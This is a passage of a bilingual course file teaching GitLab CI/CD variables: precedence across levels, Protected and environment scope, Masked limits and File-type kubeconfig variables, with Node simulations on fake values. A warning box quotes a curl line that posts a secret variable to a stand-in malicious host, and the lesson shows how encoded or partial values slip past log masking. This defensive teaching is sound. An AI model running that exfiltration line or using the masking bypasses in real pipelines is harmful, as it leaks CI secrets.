<div class="kv"><span class="k">Anchor / alias (neo / lời gọi lại)</span><span class="v">Cú pháp YAML <code>&amp;ten</code> và <code>*ten</code>, chỉ trong một tệp.</span></div>
<div class="kv"><span class="k">Hidden job (job ẩn)</span><span class="v">Tên bắt đầu bằng dấu chấm; không chạy, dùng làm khuôn.</span></div>
<div class="kv"><span class="k">extends (kế thừa)</span><span class="v">Job gộp sâu cấu hình từ khuôn; mảng bị thay.</span></div>
<div class="kv"><span class="k">!reference (tham chiếu)</span><span class="v">Thẻ của GitLab để lấy đúng một phần cấu hình của job khác.</span></div>
<div class="kv"><span class="k">include (kéo cấu hình)</span><span class="v">Trộn tệp YAML khác vào pipeline.</span></div>
<div class="kv"><span class="k">Component (khối dùng lại)</span><span class="v">Cấu hình có phiên bản, nhận input, đăng được lên Catalog.</span></div>
<div class="kv"><span class="k">Pin (ghim phiên bản)</span><span class="v">Chỉ đúng một bản bằng SHA hoặc tag.</span></div>
<div class="kv"><span class="k">integrity (kiểm toàn vẹn)</span><span class="v">Mã băm SHA256 của tệp remote; sai là pipeline hỏng.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Anchor chỉ sống trong một tệp và gộp một tầng; <code>extends</code> gộp sâu và đi qua include.</li>
<li>Mảng không bao giờ tự nối; muốn chèn thì dùng <code>!reference</code>.</li>
<li>Tệp chính thắng tệp include, và job trùng tên được gộp chứ không báo lỗi.</li>
<li>Ghim SHA hoặc tag được bảo vệ; theo nhánh là để người khác đổi pipeline của bạn.</li>
<li>Component cho giao diện rõ bằng <code>inputs</code>, sai là lỗi ngay lúc tạo pipeline.</li>
<li>Trước khi sửa, mở cấu hình đã ghép và trả lời "khoá này đến từ đâu".</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/yaml/includes/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">GitLab — Use CI/CD configuration from other files</span><span class="lc-sub">Quy tắc gộp include, ghi đè, giới hạn số tệp.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/yaml_optimization/" target="_blank" rel="noopener">
  <span class="lc-ico">⚓</span>
  <span class="lc-body"><span class="lc-title">GitLab — Optimize CI/CD YAML</span><span class="lc-sub">Anchor, extends, !reference với ví dụ kết quả sau khi mở.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/components/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD components</span><span class="lc-sub">Cấu trúc project, phiên bản, đăng Catalog, khuyến nghị bảo mật.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/inputs/" target="_blank" rel="noopener">
  <span class="lc-ico">🎛️</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD inputs</span><span class="lc-sub">spec:inputs: kiểu, default, options, regex.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🕵️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update 2021</span><span class="lc-sub">Thông báo chính thức về script Bash Uploader bị sửa.</span></span>
</a>
</div>
`,
    },
    {
      title: "7.4 — CI/CD variables: protected, masked, file type, and where they leak|||7.4 — Biến CI/CD: protected, masked, kiểu file, và chỗ chúng rò",
      slug: "jgc-7-4-bien",
      type: "LESSON",
      isFreePreview: true,
      description: "Ba tầng biến của GitLab và thứ tự ghi đè, Protected và environment scope, điều kiện và giới hạn của Masked, biến kiểu File cho kubeconfig, và các đường rò bí mật.",
      content: `${SL('jgc-07-4')}
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Lesson 7.4 · GitLab CI/CD variables</span>
<h2>A CI/CD variable is only safe when you know which job receives it, who can override it, and how it can leak</h2>
<p class="lead">This lesson answers: whether to define a variable on the project, group or instance; why a deploy job suddenly "cannot see" a secret; what the <em>Masked</em> box hides and what it does not; and how to store a kubeconfig (the login file for a Kubernetes cluster). Afterwards you can predict which value a job gets, and review a <code>.gitlab-ci.yml</code> for leaks.</p>

<p>First week of an internship: the <code>deploy-production</code> job is red with a "missing KUBECONFIG" line. You open Settings and the <code>KUBECONFIG</code> variable is right there. A teammate asks three things back: is the variable <em>Protected</em>, is the branch you ran on protected, and which <code>environment</code> does the job declare. This lesson lets you answer all three yourself.</p>

<div class="callout ok"><p>↪ Covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — masking secrets</a>: log masking searches for the exact stored string and replaces it; a transformed value gets through.</p></div>
<p><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">Lesson 6.1</a> of this course introduced <em>Protected</em> and <em>environment scope</em>. This lesson goes through GitLab's full rules: three levels, who wins, the conditions for Masked, File-type variables and the leak paths.</p>

<p>You need: the <code>jgc-lab</code> folder with <code>js-yaml</code> installed, the <code>labflow</code> project and the runner tagged <code>jgc-lab</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>; Node 22 or later; <code>bash</code> (WSL or Git Bash on Windows); <code>kubectl</code> (the Kubernetes command-line tool, installed from its official page — no cluster is needed here). Create <code>jgc-lab/b74</code>; every file of this lesson sits side by side in it.</p>

<h3>What a CI/CD variable is, and how it reaches a job</h3>
<p>A <strong>CI/CD variable</strong> is a name and a value that GitLab puts into the environment of a job. In <code>script</code> you read it like any environment variable: <code>$API_TOKEN</code>. Picture it this way: <code>.gitlab-ci.yml</code> is the duty roster pinned in the corridor, readable by anyone who can get into the repository. A variable in Settings is an envelope in the manager's cabinet, handed to the right person when their shift starts.</p>
<p>So the first rule: a value written under <code>variables:</code> in YAML is <strong>not a secret</strong>. GitLab's documentation says variables saved in <code>.gitlab-ci.yml</code> are visible to all users with access to the repository. Ports, environment names and registry (package store) addresses can live there. Passwords cannot.</p>
<div class="kv-grid">
<div class="kv"><span class="k">variables: in YAML</span><span class="v">Lives in Git, visible to every repo reader, goes through review. For ordinary configuration.</span></div>
<div class="kv"><span class="k">Settings → CI/CD → Variables</span><span class="v">Not in Git. Has the Protected, Masked, Variable/File type and environment scope options.</span></div>
<div class="kv"><span class="k">pipeline variable</span><span class="v">Entered at run time: "New pipeline", a schedule, the API or a trigger.</span></div>
<div class="kv"><span class="k">predefined variable</span><span class="v">Set by GitLab, names start with <code>CI_</code>, for example <code>CI_COMMIT_BRANCH</code>.</span></div>
</div>

<h3>Three places to define them: project, group, instance</h3>
<p>A <strong>project</strong> is one repository. A <strong>group</strong> is a folder of projects (like a department). The <strong>instance</strong> is the company's whole GitLab server. A variable defined higher up reaches more projects, like building rules versus the rules of one room.</p>
<table><thead><tr><th>Level</th><th>Who can create</th><th>Who receives</th><th>Good for</th></tr></thead><tbody>
<tr><td>Project</td><td>A member with the Maintainer role</td><td>Pipelines of that project</td><td>The app's own database password or kubeconfig</td></tr>
<tr><td>Group</td><td>A group member with the Owner role</td><td>Every project in the group, including subgroups</td><td>A team's shared package publishing account</td></tr>
<tr><td>Instance</td><td>An administrator of the GitLab server</td><td>Every project on the server</td><td>Proxy address, internal npm registry</td></tr>
</tbody></table>
<p>The higher the level, the more people share it, so the fewer secrets belong there. A token on the instance is readable by another team's project too.</p>

<h3>Same name twice: who wins</h3>
<p>The name <code>LOG_LEVEL</code> can be defined in several places. GitLab has a fixed precedence. From the top down, an upper layer overrides a lower one:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 (strongest)</span><span class="lz-v">Variables from a pipeline execution policy or scan execution policy</span></div>
<div class="lz-layer"><span class="lz-k">2</span><span class="lz-v">Variables typed in when running a manual job</span></div>
<div class="lz-layer"><span class="lz-k">3</span><span class="lz-v">Pipeline variables: run page, schedule, API, trigger, upstream pipeline</span></div>
<div class="lz-layer"><span class="lz-k">4 → 6</span><span class="lz-v">Settings: project, then group (the closest subgroup wins), then instance</span></div>
<div class="lz-layer"><span class="lz-k">7</span><span class="lz-v">Variables from the dotenv report of an earlier job</span></div>
<div class="lz-layer"><span class="lz-k">8</span><span class="lz-v"><code>.gitlab-ci.yml</code>: rules:variables, job variables, workflow:rules:variables, top-level variables</span></div>
<div class="lz-layer"><span class="lz-k">9 → 10</span><span class="lz-v">Deployment variables, then predefined <code>CI_…</code> variables</span></div>
</div>
<p>The surprise for newcomers: <strong>a variable in Settings beats a variable in the YAML file</strong>. You read <code>NODE_ENV: test</code> in the file, yet the job runs with something else because somebody defined <code>NODE_ENV</code> in Settings. (A <em>dotenv</em> file is a list of <code>NAME=value</code> lines that one job exports so later jobs receive them as variables.)</p>

<h3>Try it 1: predict what each job receives</h3>
<p>No GitLab is needed for this step. <code>kho-bien.yml</code> ("variable store") plays the role of the Settings screens; every value is fake:</p>
<pre><code class="language-yaml"># FAKE variable store: stands in for Settings → CI/CD → Variables. No real secrets.
instance:
  - { key: NPM_REGISTRY, value: 'https://npm.cong-ty.example' }
  - { key: LOG_LEVEL, value: warn }
group:
  - { key: LOG_LEVEL, value: info }
  - { key: REGISTRY_USER, value: ci-labflow }
project:
  - { key: LOG_LEVEL, value: debug }
  - { key: NODE_ENV, value: production }
  - { key: KUBECONFIG, value: kubeconfig-STAGING, scope: staging, type: file }
  - { key: KUBECONFIG, value: kubeconfig-PROD, scope: production, type: file, protected: true }
  - { key: DB_PASSWORD, value: mat-khau-gia-prod, scope: production, protected: true }</code></pre>
<p>And this is <code>labflow.gitlab-ci.yml</code>, a pipeline with a test job and two deploy jobs:</p>
<pre><code class="language-yaml">stages: [test, deploy]

default:
  image: node:22
  tags: [jgc-lab]

variables:
  NODE_ENV: test
  LOG_LEVEL: error

test:
  stage: test
  script:
    - ./ci/test.sh

deploy-staging:
  stage: deploy
  environment: staging
  script:
    - ./ci/kiem-kube.sh labflow-staging

deploy-production:
  stage: deploy
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - ./ci/kiem-kube.sh labflow-production</code></pre>
<p><code>environment: staging</code> labels which environment a job deploys to (staging = a rehearsal copy; production = where real users are). <code>when: manual</code> means the job waits for a click. Save the program <code>01-ai-thay-gi.mjs</code> ("who sees what"):</p>
<pre><code class="language-javascript">// SIMULATION: which variables each job gets and from which level. Not GitLab code.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables');
const doc = (t) =&gt; yaml.load(fs.readFileSync(new URL(t, import.meta.url), 'utf8'));
const kho = doc('kho-bien.yml');
const ci = doc('labflow.gitlab-ci.yml');

// lowest first: later writes override earlier ones
function bienCuaJob(ten, refBaoVe) {
  const job = ci[ten];
  const ket = new Map();
  const dat = (key, value, tu) =&gt; ket.set(key, { value, tu });
  for (const [k, v] of Object.entries(ci.variables ?? {})) dat(k, v, 'yml chung');
  for (const [k, v] of Object.entries(job.variables ?? {})) dat(k, v, 'yml job');
  for (const tang of ['instance', 'group', 'project']) {
    for (const b of kho[tang]) {
      if (b.protected &amp;&amp; !refBaoVe) continue; // protected: protected refs only
      if (b.scope &amp;&amp; b.scope !== job.environment) continue; // environment scope
      dat(b.key, b.value, tang);
    }
  }
  return ket;
}

const canXem = ['NODE_ENV', 'LOG_LEVEL', 'KUBECONFIG', 'DB_PASSWORD'];
const caThu = [
  ['test', 'feature/dat-phong', false],
  ['deploy-staging', 'feature/dat-phong', false],
  ['deploy-production', 'main', true],
  ['deploy-production', 'main (quên bảo vệ)', false],
];
for (const [job, ref, baoVe] of caThu) {
  console.log(&#96;&#92;n&#36;{job} @ &#36;{ref}&#96;);
  const ket = bienCuaJob(job, baoVe);
  for (const k of canXem) {
    const b = ket.get(k);
    console.log(&#96;  &#36;{k.padEnd(12)} &#36;{b ? &#96;&#36;{b.value}  &lt;- &#36;{b.tu}&#96; : '(không có)'}&#96;);
  }
}</code></pre>
<p>Run <code>node 01-ai-thay-gi.mjs</code>. The first line says it is a simulation:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables

test @ feature/dat-phong
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   (không có)
  DB_PASSWORD  (không có)

deploy-staging @ feature/dat-phong
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   kubeconfig-STAGING  &lt;- project
  DB_PASSWORD  (không có)

deploy-production @ main
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   kubeconfig-PROD  &lt;- project
  DB_PASSWORD  mat-khau-gia-prod  &lt;- project

deploy-production @ main (quên bảo vệ)
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   (không có)
  DB_PASSWORD  (không có)</div>
<p>Point by point (<code>&lt;-</code> names the level that supplied the value; "không có" means the job did not get it; "quên bảo vệ" means "forgot to protect"):</p>
<ul>
<li>The <code>test</code> job's <code>NODE_ENV</code> is <code>production</code> although the YAML says <code>test</code>. The project variable overrode it. With Express that changes how the app behaves during tests.</li>
<li><code>LOG_LEVEL</code> is defined in four places (instance, group, project, YAML); project wins.</li>
<li><code>KUBECONFIG</code> has two entries with one name, each with its own environment scope. Each job gets its own.</li>
<li>Last block: somebody forgot to protect <code>main</code>. Both Protected variables vanish, with no warning at all.</li>
</ul>
<p>The simulation keeps: instance → group → project overriding YAML variables, Protected filtering, exact scope matching. It leaves out: pipeline variables, dotenv, rules, subgroups, wildcard scopes.</p>

<h3>What if the person running the pipeline changes a variable</h3>
<p>Pipeline variables rank <em>above</em> project variables. A user with the Developer role may be allowed to pass variables at run time. Imagine a script that sends a token to <code>$API_HOST</code>. Whoever can change <code>API_HOST</code> when starting the run does not need to read the token: they tell the job to send it to their machine.</p>
<p>GitLab has a setting for the minimum role allowed to pass pipeline variables (under Settings → CI/CD → Variables; in the API it is <code>ci_pipeline_variables_minimum_override_role</code>). The levels include <code>no_one_allowed</code>, <code>owner</code>, <code>maintainer</code>, <code>developer</code>. According to the documentation at the time of writing, new namespaces (an account or group) on GitLab.com default to <code>no_one_allowed</code>, while self-managed installations default to <code>maintainer</code>. The error "Insufficient permissions to set pipeline variables" comes from this setting. It does not affect project or group variables.</p>

<h3>Protected: a key handed only to the production shift</h3>
<p>A <strong>Protected</strong> variable exists only in pipelines running on <strong>protected branches or protected tags</strong>. "Protected" is a repository setting that limits who may push and merge to that branch (or create that tag). Push a <code>feature/…</code> branch and print the variable: nothing appears, because it was never sent to the job.</p>
<p>View or enable it under Settings → Repository → <strong>Branch rules</strong> (older GitLab versions label it <strong>Protected branches</strong>); for tags, under Settings → Repository → <strong>Protected tags</strong>. The default branch is usually protected already, but check anyway.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Pipeline created</span><span class="lz-d">GitLab knows which ref (branch or tag name) it runs on.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Protected filter</span><span class="lz-d">If the ref is not protected, every Protected variable is dropped.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Scope filter</span><span class="lz-d">The job's environment is compared with the variable's scope.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Runner receives</span><span class="lz-d">Only variables that passed both gates are in the job environment.</span></div>
</div>
<p><strong>Merge request pipelines</strong> need separate attention. Per the documentation they may use Protected variables and runners only when all of these hold: the project enables "Allow merge request pipelines to access protected variables and runners"; source <em>and</em> target branches are both protected; the triggering user has push/merge access to the target branch; both branches are in the same project. Merge requests from a <strong>fork</strong> (someone else's copy of the repo) cannot.</p>
<p>The default <strong>environment scope</strong> is <code>*</code>, which matches every job. <code>production</code> matches only <code>production</code>; <code>review/*</code> matches <code>review/feature-1</code> and <code>review/feature-2</code>. Scope gets the <em>right</em> value to a job; <em>keeping people out</em> is what Protected does. Two more notes: the documentation advises against using scoped variables with <code>rules</code> or <code>include</code>; and the pages read while writing do not say which entry wins when several scopes of one name match the same job, so do not define overlapping scopes.</p>
<div class="note-ct"><p><strong>A real cuongthai.com story, 10 October 2026:</strong> tests and dev runs on a personal machine used the real R2 keys, so test junk landed in the production bucket (98 files cleaned by hand) and one automated run sent real email. That was a personal machine, not GitLab, but the lesson is identical: the test environment <em>must not hold</em> production keys. In GitLab the equivalent is two sets of variables by scope, with the production set Protected.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — a Protected variable is missing and the job says nothing.</strong> A filtered variable is simply empty. <code>echo "Authorization: $API_TOKEN"</code> still runs, and the error shows up far from its cause (an HTTP 401 from another service). Avoid it: check at the top of the script so the job fails right there with an explanation (how to write it is shown just below this box). Then check in order: is the branch protected → the job's environment → the variable name.</p></div>
<p>The same check is written differently depending on where it lives. In a <code>.sh</code> file, write it as is:</p>
<pre><code class="language-bash">: "&#36;{API_TOKEN:?missing API_TOKEN}"</code></pre>
<p>In the <code>script:</code> of <code>.gitlab-ci.yml</code>, wrap the <strong>whole line</strong> in single quotes:</p>
<pre><code class="language-yaml">deploy:
  script:
    # Quote the WHOLE line, or YAML misreads the leading ":"
    - ': "&#36;{API_TOKEN:?missing API_TOKEN}"'
    - ./deploy.sh</code></pre>
<p>Why: unquoted, YAML reads the leading <code>:</code> with its own syntax (a key and value pair) instead of handing the shell a command string. Tried with <code>js-yaml</code> while writing, the unquoted form fails with <code>incomplete explicit mapping pair</code>, while the quoted form loads as exactly one string. The single quotes tell YAML "this is one string"; the double quotes inside reach the shell intact.</p>

<h3>Masked: hidden in the log, with conditions</h3>
<p>Each variable has a visibility level. <strong>Visible</strong>: no restriction. <strong>Masked</strong>: the value is replaced by <code>[MASKED]</code> in the job log. <strong>Masked and hidden</strong>: masked in logs and not revealable on the Settings page; it can only be chosen when creating a new variable. The documentation says that from GitLab 18.3 the default for a new variable is Masked; your company's server may be older, so look at the box before saving.</p>
<p>Not every value can be masked. Conditions: <strong>a single line, no spaces, at least 8 characters</strong>, and not equal to the name of an existing variable. If "Expand variable reference" is on (so <code>$NAME</code> inside the value gets substituted), the only non-alphanumeric characters allowed are <code>_ : @ - + . ~ = /</code>. With it off, all characters are allowed; the documentation recommends turning it off for masked variables.</p>
<p>Seven fake values in <code>gia-tri-thu.json</code> and a checker for the conditions:</p>
<pre><code class="language-json">[
  { "key": "API_TOKEN", "value": "tok-gia-9f3a1c77", "expand": false },
  { "key": "PIN", "value": "483920", "expand": false },
  { "key": "CAU_MAT_KHAU", "value": "ngua xanh an co", "expand": false },
  { "key": "DB_PASSWORD", "value": "Xk9!mật?khẩu", "expand": true },
  { "key": "DB_PASSWORD_2", "value": "Xk9!gia#2026?ok", "expand": false },
  { "key": "KUBECONFIG", "value": "apiVersion: v1&#92;nkind: Config", "expand": false },
  { "key": "MOI_TRUONG", "value": "NODE_ENV", "expand": false }
]</code></pre>
<pre><code class="language-javascript">// SIMULATION: would GitLab's "Masked" option accept a value.
import fs from 'node:fs';

console.log('MÔ PHỎNG (không phải GitLab thật) — điều kiện theo docs.gitlab.com/ci/variables');
const ds = JSON.parse(fs.readFileSync(new URL('gia-tri-thu.json', import.meta.url), 'utf8'));
const tenBienKhac = new Set(['NODE_ENV', 'CI_COMMIT_SHA', ...ds.map((b) =&gt; b.key)]);

function lyDoTuChoi({ value, expand }) {
  const loi = [];
  if (value.includes('&#92;n')) loi.push('nhiều dòng');
  else if (/&#92;s/.test(value)) loi.push('có khoảng trắng');
  if (value.length &lt; 8) loi.push('ngắn hơn 8 ký tự');
  if (tenBienKhac.has(value)) loi.push('trùng tên một biến');
  // with "Expand variable reference" on: letters, digits and _ : @ - + . ~ = / only
  if (expand &amp;&amp; !/^[A-Za-z0-9_:@&#92;-+.~=/&#92;s]*$/.test(value)) loi.push('ký tự không cho phép khi bật expand');
  return loi;
}

for (const b of ds) {
  const loi = lyDoTuChoi(b);
  const kq = loi.length ? &#96;TỪ CHỐI: &#36;{loi.join('; ')}&#96; : 'che được';
  console.log(&#96;&#36;{b.key.padEnd(14)} expand=&#36;{b.expand ? 'bật' : 'tắt'}  &#36;{kq}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — điều kiện theo docs.gitlab.com/ci/variables
API_TOKEN      expand=tắt  che được
PIN            expand=tắt  TỪ CHỐI: ngắn hơn 8 ký tự
CAU_MAT_KHAU   expand=tắt  TỪ CHỐI: có khoảng trắng
DB_PASSWORD    expand=bật  TỪ CHỐI: ký tự không cho phép khi bật expand
DB_PASSWORD_2  expand=tắt  che được
KUBECONFIG     expand=tắt  TỪ CHỐI: nhiều dòng
MOI_TRUONG     expand=tắt  TỪ CHỐI: trùng tên một biến</div>
<p>("che được" = can be masked; "TỪ CHỐI" = rejected; reasons: shorter than 8 characters, contains spaces, characters not allowed with expand on, multiple lines, equals a variable name.) A 6-digit PIN cannot be masked. A password containing <code>!</code> or <code>?</code> needs expand turned off. A multi-line kubeconfig <strong>can never be masked</strong>. The real UI refuses to save; the simulation only repeats the conditions above.</p>

<h3>Masked and still leaking: only the exact stored string is replaced</h3>
<p>An example close to Node developers: Prisma's <code>DATABASE_URL</code> is Masked. The app fails and prints just the password it extracted from the URL. What happens?</p>
<pre><code class="language-javascript">// SIMULATED log masker: replaces only the EXACT stored string. All values are fake.
console.log('MÔ PHỎNG (không phải GitLab Runner thật) — theo mục "Mask a CI/CD variable" của docs.gitlab.com');
const DATABASE_URL = 'postgresql://labflow:' + 'Mk-gia-77-xyz' + '@db.noi-bo:5432/labflow';
const biMatDaChe = [DATABASE_URL];
const che = (dong) =&gt; biMatDaChe.reduce((s, v) =&gt; s.split(v).join('[MASKED]'), dong);
const log = (nhan, dong) =&gt; console.log(&#96;&#36;{nhan.padEnd(24)} &#36;{che(dong)}&#96;);

const url = new URL(DATABASE_URL);
log('in nguyên giá trị', DATABASE_URL);
log('nằm giữa câu lỗi', &#96;Error: cannot reach &#36;{DATABASE_URL} (timeout)&#96;);
log('chỉ in mật khẩu', &#96;auth failed, password="&#36;{url.password}"&#96;);
log('in từng phần', &#96;host=&#36;{url.hostname} user=&#36;{url.username} pass=&#36;{url.password}&#96;);
log('mã hoá URL', &#96;GET /health?db=&#36;{encodeURIComponent(DATABASE_URL)}&#96;);
log('base64', Buffer.from(DATABASE_URL).toString('base64'));
log('đảo ngược', [...DATABASE_URL].reverse().join(''));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner thật) — theo mục "Mask a CI/CD variable" của docs.gitlab.com
in nguyên giá trị        [MASKED]
nằm giữa câu lỗi         Error: cannot reach [MASKED] (timeout)
chỉ in mật khẩu          auth failed, password="Mk-gia-77-xyz"
in từng phần             host=db.noi-bo user=labflow pass=Mk-gia-77-xyz
mã hoá URL               GET /health?db=postgresql%3A%2F%2Flabflow%3AMk-gia-77-xyz%40db.noi-bo%3A5432%2Flabflow
base64                   cG9zdGdyZXNxbDovL2xhYmZsb3c6TWstZ2lhLTc3LXh5ekBkYi5ub2ktYm86NTQzMi9sYWJmbG93
đảo ngược                wolfbal/2345:ob-ion.bd@zyx-77-aig-kM:wolfbal//:lqsergtsop</div>
<p>(Row labels: printed whole, inside an error sentence, password only, in parts, URL encoded, base64, reversed.) Only the first two rows are hidden. The password on its own is not the stored string. Neither is the URL-encoded, base64 or reversed form. This simulation replaces exact strings only; the real runner may handle a few more cases, but do not rely on that. GitLab's documentation says plainly that masking is <em>not a guaranteed way</em> to stop malicious users from getting values.</p>
<p>If the password alone must be masked too, make it a separate Masked variable and assemble the URL in the script.</p>
<div class="callout danger"><p><strong>The attacker's view.</strong> Anyone who can write a command in a job that has a variable can take it, masked or not. GitLab's documentation gives exactly this example, one line that sends a variable out:</p>
<pre><code class="language-bash">curl --request POST --data "secret_variable=$SECRET_VARIABLE" "https://maliciouswebsite.abcd/"</code></pre>
<p>(Not run in this lesson.) There is nothing in the log to mask, because the value travels over the network. A relative of this on GitHub Actions: in March 2025 the popular action <code>tj-actions/changed-files</code> had code injected that exposed secrets in CI logs (CVE-2025-30066). Other people's code running in your job is code that holds your variables. Defences: Protected, review every CI file change, pin <code>include</code> versions (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>), and read the code before running a pipeline for a fork merge request — the documentation warns that running it in the parent project lets it reach the variables.</p></div>

<h3>File-type variables: hand over a path, not the content</h3>
<p>There are two types. <strong>Variable</strong>: the environment variable holds the value. <strong>File</strong>: the runner writes the value to a temporary file and the environment variable holds the <strong>path</strong> to it. Picture it: instead of reading a code aloud, you give the number of the locker holding the envelope.</p>
<p>A <strong>kubeconfig</strong> is a YAML file with the cluster address, the login identity and the context (the selected "cluster + user + namespace" combination). <code>kubectl</code> reads the <code>KUBECONFIG</code> environment variable and treats it as a path. So a File variable named <code>KUBECONFIG</code> works immediately, with no conversion line. Clusters themselves are taught in the <a href="/courses/kubernetes">Kubernetes</a> course (still being written).</p>
<p>The script <code>ci-kiem-kube.sh</code> (saved in the repo as <code>ci/kiem-kube.sh</code>, "check kube") blocks a very real accident: deploying to the wrong cluster.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Usage: ./ci/kiem-kube.sh &lt;expected-context-name&gt;
# KUBECONFIG is a File-type variable: its value is the PATH to a file.
set -euo pipefail
mong="$1"
: "&#36;{KUBECONFIG:?thiếu KUBECONFIG (biến protected trên ref không bảo vệ, hoặc sai environment scope)}"
test -s "$KUBECONFIG" || { echo "KUBECONFIG không trỏ tới một tệp có nội dung" &gt;&amp;2; exit 1; }
thuc="$(kubectl config current-context)"
if [ "$thuc" != "$mong" ]; then
  echo "SAI CỤM: đang là '$thuc', cần '$mong'" &gt;&amp;2
  exit 1
fi
echo "đúng cụm: $thuc"</code></pre>
<p><code>: "&#36;{KUBECONFIG:?…}"</code> stops the script with a message if the variable is empty. <code>test -s</code> asks "does the file exist and is it non-empty". The program below plays the runner (writing the temporary file), then runs real <code>bash</code> and <code>kubectl</code>. Run <code>chmod +x ci-kiem-kube.sh</code> first:</p>
<pre><code class="language-javascript">// The "GitLab writes a temp file" part is SIMULATED; bash and kubectl are REAL (no cluster).
import fs from 'node:fs';
import { spawnSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { fileURLToPath } from 'node:url';

console.log('MÔ PHỎNG phần GitLab ghi tệp tạm (docs.gitlab.com/ci/variables); bash + kubectl chạy thật');
const goc = fileURLToPath(new URL('tmp/', import.meta.url));
fs.rmSync(goc, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{goc}labflow.tmp&#96;, { recursive: true });

const token = 'token-gia-' + randomBytes(6).toString('hex'); // generated at run time, works nowhere
const kubeconfig = &#96;apiVersion: v1
kind: Config
current-context: labflow-staging
clusters:
- name: staging
  cluster: { server: https://127.0.0.1:20400 }
users:
- name: deployer
  user: { token: &#36;{token} }
contexts:
- name: labflow-staging
  context: { cluster: staging, user: deployer, namespace: labflow }
&#96;;
const tep = &#96;&#36;{goc}labflow.tmp/KUBECONFIG&#96;;
fs.writeFileSync(tep, kubeconfig, { mode: 0o600 });

const env = { PATH: process.env.PATH, HOME: goc, KUBECONFIG: tep };
const script = fileURLToPath(new URL('ci-kiem-kube.sh', import.meta.url));
function chay(lenh, them = {}) {
  console.log(&#96;&#92;n$ &#36;{lenh.split(script).join('./ci/kiem-kube.sh')}&#96;);
  const r = spawnSync('bash', ['-c', lenh], { env: { ...env, ...them }, encoding: 'utf8', timeout: 15000 });
  const ra = (r.stdout + r.stderr).split(goc).join('/builds/').split(script).join('./ci/kiem-kube.sh');
  process.stdout.write(ra);
  if (r.status !== 0) console.log(&#96;(mã thoát &#36;{r.status})&#96;);
}

chay('echo "$KUBECONFIG"');
chay('printenv | grep -c token-gia || true');
chay(&#96;"&#36;{script}" labflow-staging&#96;);
chay(&#96;"&#36;{script}" labflow-production&#96;);
chay('kubectl config view | grep -n token');
chay('cat "$KUBECONFIG" | grep -n token');
chay(&#96;"&#36;{script}" labflow-staging&#96;, { KUBECONFIG: '' });
fs.rmSync(goc, { recursive: true, force: true });</code></pre>
<div class="out">MÔ PHỎNG phần GitLab ghi tệp tạm (docs.gitlab.com/ci/variables); bash + kubectl chạy thật

$ echo "$KUBECONFIG"
/builds/labflow.tmp/KUBECONFIG

$ printenv | grep -c token-gia || true
0

$ "./ci/kiem-kube.sh" labflow-staging
đúng cụm: labflow-staging

$ "./ci/kiem-kube.sh" labflow-production
SAI CỤM: đang là 'labflow-staging', cần 'labflow-production'
(mã thoát 1)

$ kubectl config view | grep -n token
17:    token: REDACTED

$ cat "$KUBECONFIG" | grep -n token
9:  user: { token: token-gia-fce9911f3cd1 }

$ "./ci/kiem-kube.sh" labflow-staging
./ci/kiem-kube.sh: line 6: KUBECONFIG: thiếu KUBECONFIG (biến protected trên ref không bảo vệ, hoặc sai environment scope)
(mã thoát 1)</div>
<p>Command by command ("đúng cụm" = right cluster, "SAI CỤM" = WRONG CLUSTER, "mã thoát" = exit code, "thiếu" = missing):</p>
<ul>
<li><code>echo "$KUBECONFIG"</code> shows only a path. <code>printenv</code> contains no token (count 0). This is the benefit the documentation names: dumping the environment does not reveal the content.</li>
<li>The script accepts <code>labflow-staging</code> and refuses when it expects <code>labflow-production</code>.</li>
<li><code>kubectl config view</code> hides the token by itself (<code>REDACTED</code>). <code>cat</code> prints it in full. A multi-line value cannot be Masked: one debugging <code>cat</code> leaks it.</li>
<li>In the last run the variable is empty (like a Protected variable on an ordinary branch): the script fails at once and says why. Bash's line number and wording may differ on your machine.</li>
</ul>
